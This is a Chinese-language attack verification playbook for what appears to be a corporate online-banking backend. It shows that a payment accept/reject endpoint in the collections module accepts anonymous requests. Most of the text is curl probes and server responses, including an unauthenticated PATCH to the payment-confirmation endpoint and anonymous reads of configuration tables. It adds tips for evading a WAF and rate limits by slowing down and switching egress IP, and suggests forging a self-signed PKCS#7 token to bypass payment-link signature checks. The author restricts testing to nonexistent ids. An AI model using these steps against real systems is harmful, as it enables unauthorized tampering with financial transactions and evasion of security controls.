# OBE 收款模块「资金确认」端点匿名可达（Pago Informado 接受/拒付缺鉴权）

## 1. 前置条件
- 目标是企业网银 SPA 的 per-module BFF 面，接口路径形如：
  `/obe/modulos/cobros/recaudaciones/api/v1.0/cobros/{id_cobro}/aceptacion-pago-informado`
- 无需账号 / Cookie / Authorization。
- 本机挂了系统 HTTP 代理时必须 `--noproxy '*'`（否则代理会造出假 200 / 假 500）。
- **必须用不存在的 `id_cobro`**（如 999999999）。该端点是收款的「接受/拒付」动作（Aceptado/Rechazado），用真实 id 会改写真实收款确认状态。
- 串行探测，间隔 ≥4s，单发验证即可。

## 2. 端点契约来源（黑盒定位）
模块前端 bundle（如 `i36147/c373.js`）里可 grep 到 `aceptarRechazarPagoInformado`，
同 bundle 还含 `publicacion-manual`、`cobros-sin-identificar`、`cobros-recibidos`、
`parametrias/*`。资金链路：收款登记 → 待确认 → 接受/拒付 → 结算。

## 3. 先做只读面测绘（低成本、零风险）
```bash
B=https://<HOST>/obe/modulos/cobros/recaudaciones/api/v1.0
curl -sS --noproxy '*' -H 'Accept: application/json' \
  "$B/parametrias/medios-pago-cobros-recibidos"        -o mp.json -w '%{http_code}\n'
curl -sS --noproxy '*' -H 'Accept: application/json' \
  "$B/parametrias/estados-cobros-recibidos"            -o es.json -w '%{http_code}\n'
# 同类还有 medios-pago-cobros-sin-identificar / estados-cobros-sin-identificar
```
判据：200 + JSON 数组（本环境实测 14 种支付通道 / 9 种结算状态；未识别收款侧 23 种 / 3 状态）
→ 参数表接口匿名可读，BFF 侧未做鉴权。

## 4. 资金确认端点匿名可达判定（核心）
```bash
curl -sS --noproxy '*' -i -X PATCH \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json' \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  --data '{}' \
  "$B/cobros/999999999/aceptacion-pago-informado"
```

实测响应：
```http
HTTP/1.1 500 Internal Server Error

{"estado":"InternalServerError","codigo":"500","tipo":"technical",
 "detalle":"se ha producido un error inesperado",
 "errores":[{"codigo":"00001","titulo":"Error técnico genérico",
   "origen":"/obe/modulos/cobros/recaudaciones/api/v1.0/cobros/999999999/aceptacion-pago-informado",
   "detalle":"System.NullReferenceException:  Object reference not set to an instance of an object."}]}
```

## 5. 判据
- **成立**：500 + `System.NullReferenceException` + `errores[].origen` 回显自身路径。
  说明请求已穿过认证层进入业务处理层（对象未加载即抛 NRE），该「资金确认」动作没有鉴权闸门；
  一旦拿到有效 `id_cobro`，匿名者即可把真实收款的确认状态改成接受/拒付。
- **不成立**：401 / 403；或网关统一错误页，且换成合法 JSON 结构仍不进业务层。
- 200/204 也属强证据，但风险更高（可能真写入），**不要用真实 id 去试**。

## 6. 失败/误判的常见原因
- 带了系统代理 → 拿到代理返回的页面，误判 200/500。务必 `--noproxy '*'`。
- 缺 `Content-Type: application/json` → 被模型绑定层提前 415/400，看不到 NRE，误判"有校验"。
- 用不存在的路由/少了 `/api/v1.0` 前缀 → 404 或 SPA 回落 HTML，误判"不可达"。
- 触发 WAF/频控 → 返回 403/429/拦截页；降速到 ≥4s，必要时换出口 IP 再复测一次。
- 看到 500 就断定"服务崩了不可用"——错。`origen` 能回显完整路径 + .NET 异常原文，
  正是业务层已执行的证据。

## 7. 旁证：支付链接签发面同样匿名
```bash
curl -sS --noproxy '*' -X POST -H 'Content-Type: application/json' --data '{}' \
  "$B/publicacion-manual"        # → 400，提示 numeroConvenio 必填（进入参数校验层）
```
成功签发时响应含 `linkDePago=/Pago/Index?token=<PKCS#7 base64>`；
用自签 PKCS#7 封一段 XML 打 `/Pago/Index?token=` 可进一步判断签名校验缺失。

## 8. 操作边界
本轮只做「不存在 id + 空 body」的可达性证明，未对任何真实记录执行接受/拒付，业务数据零改写。